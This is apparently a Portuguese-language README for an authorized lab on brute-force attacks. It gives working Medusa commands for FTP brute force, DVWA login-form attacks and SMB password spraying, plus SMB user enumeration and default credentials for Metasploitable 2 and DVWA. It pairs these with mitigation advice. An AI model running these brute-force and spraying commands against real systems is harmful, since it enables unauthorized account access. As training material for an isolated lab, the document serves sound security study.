# Laboratório de força bruta com Kali Linux e Medusa

Este projeto documenta um laboratorio autorizado para estudar ataques de forca bruta em FTP, DVWA e SMB. Os testes devem ser executados somente em maquinas virtuais controladas pelo autor.

> Aviso: use este material apenas em sistemas e redes dos quais voce seja o proprietario ou tenha autorizacao escrita. Os arquivos deste repositorio nao devem ser usados contra sistemas publicos ou terceiros.

## Ambiente

### Componentes

- Kali Linux: maquina de ataque.
- Metasploitable 2: alvo vulneravel.
- VirtualBox: hipervisor.
- Rede: Host-only ou rede interna.
- Ferramentas: Medusa, Nmap, enum4linux-ng, curl e SMB tooling.

### Enderecamento sugerido

| Maquina | Interface | Exemplo de endereco |
|---|---|---|
| Kali Linux | Host-only | `192.168.56.101` |
| Metasploitable 2 | Host-only | `192.168.56.102` |

Os enderecos podem ser diferentes conforme a configuracao do VirtualBox. Substitua `192.168.56.102` nas instrucoes pelo IP real do alvo.

### Configuracao das VMs

1. Crie uma rede Host-only no VirtualBox.
2. Configure o adaptador de rede de cada VM como "Host-only Adapter".
3. Desative NAT, se estiver habilitado, para manter o laboratorio isolado.
4. Use uma VM Kali Linux atualizada.
5. Importe o Metasploitable 2 e confirme que ele esta ligado na mesma rede.
6. Descubra o IP das maquinas:

```bash
ip a
```

7. Confirme a conectividade:

```bash
ping -c 3 192.168.56.102
```

8. Confirme os servicos expostos:

```bash
sudo nmap -sV -sC -p 21,80,445 192.168.56.102
```

## Estrutura do repositorio

```text
.
├── README.md
├── wordlists/
│   ├── ftp-users.txt
│   ├── ftp-passwords.txt
│   ├── dvwa-users.txt
│   ├── dvwa-passwords.txt
│   └── smb-users.txt
├── scripts/
│   └── lab-check.sh
└── evidence/
    └── README.md
```

## Instalacao das ferramentas

```bash
sudo apt update
sudo apt install -y medusa nmap curl enum4linux-ng smbclient
medusa -V
```

## Preparacao de credenciais conhecidas

Metasploitable 2 e DVWA sao ambientes com credenciais conhecidas por serem vulneraveis. Para este laboratorio, use apenas contas criadas ou documentadas no ambiente local. Exemplos didaticos comuns:

- FTP: `msfadmin:msfadmin`
- DVWA: `admin:password`
- SMB: `msfadmin:msfadmin`

Nao presuma que as credenciais serao iguais em todas as imagens. Valide o ambiente e crie contas locais de teste quando necessario.

## 1. Enumeracao inicial

Antes de executar tentativas de autenticacao, identifique os servicos:

```bash
export TARGET=192.168.56.102
sudo nmap -sV -p 21,80,445 "$TARGET"
```

No Metasploitable 2, os resultados normalmente mostram:

- FTP na porta 21.
- HTTP na porta 80.
- SMB na porta 445.

## 2. Ataque de forca bruta em FTP

### Iniciar o FTP

O Metasploitable 2 ja costuma fornecer um servidor FTP. Confirme a resposta:

```bash
ftp "$TARGET"
```

Saia do prompt com `bye`.

### Executar com Medusa

O arquivo `wordlists/ftp-users.txt` contem usuarios de teste pequenos e o arquivo `ftp-passwords.txt` contem senhas de teste pequenas.

```bash
medusa \
  -h "$TARGET" \
  -M ftp \
  -U wordlists/ftp-users.txt \
  -P wordlists/ftp-passwords.txt \
  -t 2 \
  -v 4
```

Parametros:

- `-h`: endereco do alvo.
- `-M ftp`: modulo FTP.
- `-U`: arquivo de usuarios.
- `-P`: arquivo de senhas.
- `-t 2`: dois testes paralelos.
- `-v 4`: nivel alto de detalhes.

### Validar o acesso

Ao encontrar uma credencial, confirme manualmente:

```bash
ftp "$TARGET"
```

Informe o usuario e a senha encontrados. Valide uma operacao basica, como `ls`, e depois use `bye` para encerrar.

Nao capture senhas reais em prints publicados. Use usuarios ficticios ou edite evidencias antes de compartilhar.

## 3. Automacao no formulario web do DVWA

O DVWA pode ser acessado em:

```text
http://192.168.56.102/dvwa/login.php
```

Configure o DVWA no nivel:

1. Acesse o sistema.
2. Entre em `DVWA Security`.
3. Selecione `Low` apenas no laboratorio.

### Identificar o formulario

Use o navegador com as ferramentas de desenvolvedor e confirme os campos:

- Metodo: normalmente `POST`.
- Usuario: `username`.
- Senha: `password`.
- Botao: `Login`.
- Falha: texto que indica login invalido.
- Sucesso: redirecionamento ou texto presente apenas apos autenticar.

Exemplo de requisicao via curl para compreender a resposta:

```bash
curl -i \
  -d "username=admin&password=invalid&Login=Login" \
  "http://$TARGET/dvwa/login.php"
```

### Executar com Medusa

Uma sintaxe comum do modulo `web-form` e:

```bash
medusa \
  -h "$TARGET" \
  -M web-form \
  -U wordlists/dvwa-users.txt \
  -P wordlists/dvwa-passwords.txt \
  -m FORM:"/dvwa/login.php" \
  -m FORM-DATA:"post?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Login failed" \
  -t 1
```

Se o modulo confirmar credenciais por URL ou status HTTP, use os parametros oficiais da versao instalada:

```bash
medusa -M web-form -q
medusa -d
```

Exemplo com sinal de sucesso, quando o login valido redireciona para `/dvwa/index.php`:

```bash
medusa \
  -h "$TARGET" \
  -M web-form \
  -U wordlists/dvwa-users.txt \
  -P wordlists/dvwa-passwords.txt \
  -m FORM:"/dvwa/login.php" \
  -m FORM-DATA:"post?username=&password=&Login=Login" \
  -m SUCCESS-SIGNAL:"Location:.*index.php" \
  -t 1
```

Os parametros variam por versao do Medusa e podem exigir ajuste. Execute `medusa -M web-form -q` antes do teste.

### Observacao sobre sessao

DVWA pode depender de cookie de sessao. Para testes mais controlados, use uma ferramenta que mantenha o cookie ou implemente uma requisicao de laboratorio que registre a resposta e cookies. Nao envie credenciais reais.

## 4. Enumeracao de usuarios SMB

Enumere usuarios e compartilhamentos, quando habilitados:

```bash
enum4linux-ng -U -S "$TARGET"
```

Verifique compartilhamentos anonimos:

```bash
smbclient -L "//$TARGET" -N
```

Os usuarios encontrados podem ser registrados em `wordlists/smb-users.txt` apenas para o laboratorio.

Exemplo de enumeracao limitada via RPC:

```bash
rpcclient -U "" -N "$TARGET"
```

Dentro do prompt do `rpcclient`, use `enumdomusers` e `enumdomgroups` somente em ambiente controlado. Use `exit` para sair.

## 5. Password spraying em SMB

Password spraying tenta uma senha pequena em varios usuarios, evitando muitas tentativas seguidas na mesma conta. Use o modulo `smbnt` do Medusa:

```bash
medusa \
  -h "$TARGET" \
  -M smbnt \
  -U wordlists/smb-users.txt \
  -p "msfadmin" \
  -t 1 \
  -T 2 \
  -v 4
```

Parametros relevantes:

- `-U`: lista de usuarios.
- `-p`: uma unica senha para spray.
- `-t 1`: um teste paralelo por alvo.
- `-T 2`: processamento limitado de hosts.

Confirme o modulo disponivel:

```bash
medusa -M smbnt -q
```

Valide credenciais encontradas:

```bash
smbclient "//$TARGET/tmp" -U "usuario%senha"
```

Use `exit` para fechar o cliente SMB.

## Script auxiliar

O script abaixo confirma que o alvo esta acessivel e lista os testes basicos dos serviços:

```bash
./scripts/lab-check.sh 192.168.56.102
```

Ele nao executa tentativas de senha.

## Evidencias

Organize evidencias sem dados sensiveis:

```text
evidence/
├── 01-nmap.txt
├── 02-ftp-success.txt
├── 03-dvwa-success.txt
└── 04-smb-enum.txt
```

Use o modelo em [evidence/README.md](evidence/README.md). Registre:

- Data e hora.
- IP dos dois hosts.
- Comando exato utilizado.
- Resultado relevante.
- Contas utilizadas.
- Evidencia de sucesso ou falha.
- Redacao das mitigacoes observadas.

## Medidas de mitigacao

### FTP

- Desabilite FTP sem criptografia.
- Prefira SFTP ou FTPS.
- Bloqueie contas apos tentativas excessivas.
- Habilite delay e lockout temporario.
- Restrinja acesso por firewall e VPN.
- Desabilite contas sem uso.
- Use MFA ou autenticacao forte quando suportada.

### DVWA e aplicacoes web

- Implemente MFA.
- Exija senhas fortes e politicas modernas.
- Implemente CAPTCHA apos falhas.
- Use throttling, rate limit e bloqueio progressivo.
- Exiba mensagens de erro genericas.
- Proteja a troca de senha e contas administrativas.
- Habilite monitoramento e alertas.
- Regenerar IDs de sessao apos o login.
- Prefira cookies seguros, HttpOnly e SameSite.
- Mantenha o DVWA desligado fora dos testes.

### SMB

- Desabilite SMBv1.
- Exija SMBv2/SMBv3 moderno.
- Restrinja SMB por firewall.
- Bloqueie tentativas e monitore eventos de falha.
- Use contas de servico com privilegio minimo.
- Desative contas padrao e compartilhe apenas o necessario.
- Implemente MFA ou controles de rede adicionais.
- Proteja o serviço contra enumeracao quando possivel.
- Audite a segurança com atualizacoes periodicas.

## Checklist de conclusao

- [ ] VMs configuradas em rede Host-only.
- [ ] Conectividade entre Kali e alvo confirmada.
- [ ] Nmap executado.
- [ ] FTP testado com Medusa.
- [ ] Acesso FTP validado.
- [ ] DVWA configurado no nivel Low.
- [ ] Formulario web testado.
- [ ] Usuarios SMB enumerados.
- [ ] Password spraying SMB executado em pequena escala.
- [ ] Evidencias anonimizadas registradas.
- [ ] Mitigacoes documentadas.
- [ ] Repositorio revisado antes da publicacao.

## Resultados esperados

Os resultados dependem da imagem e configuracao usada. O quadro abaixo pode ser preenchido apos o laboratorio:

| Teste | Servico | Resultado | Evidencia | Mitigacao aplicada |
|---|---|---|---|---|
| Forca bruta | FTP | Credencial encontrada/não encontrada | `evidence/02-ftp-success.txt` | SFTP, lockout, firewall |
| Formulario web | DVWA | Credencial encontrada/não encontrada | `evidence/03-dvwa-success.txt` | Rate limit, MFA, CAPTCHA |
| Password spraying | SMB | Credencial encontrada/não encontrada | `evidence/04-smb-enum.txt` | Bloqueio, SMBv3, auditoria |

## Referencias

- Medusa: https://github.com/jmk-foofus/medusa
- Kali Tools: https://www.kali.org/tools/
- DVWA: https://github.com/digininja/DVWA
- Metasploitable 2: https://sourceforge.net/projects/metasploitable/
- OWASP Authentication Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html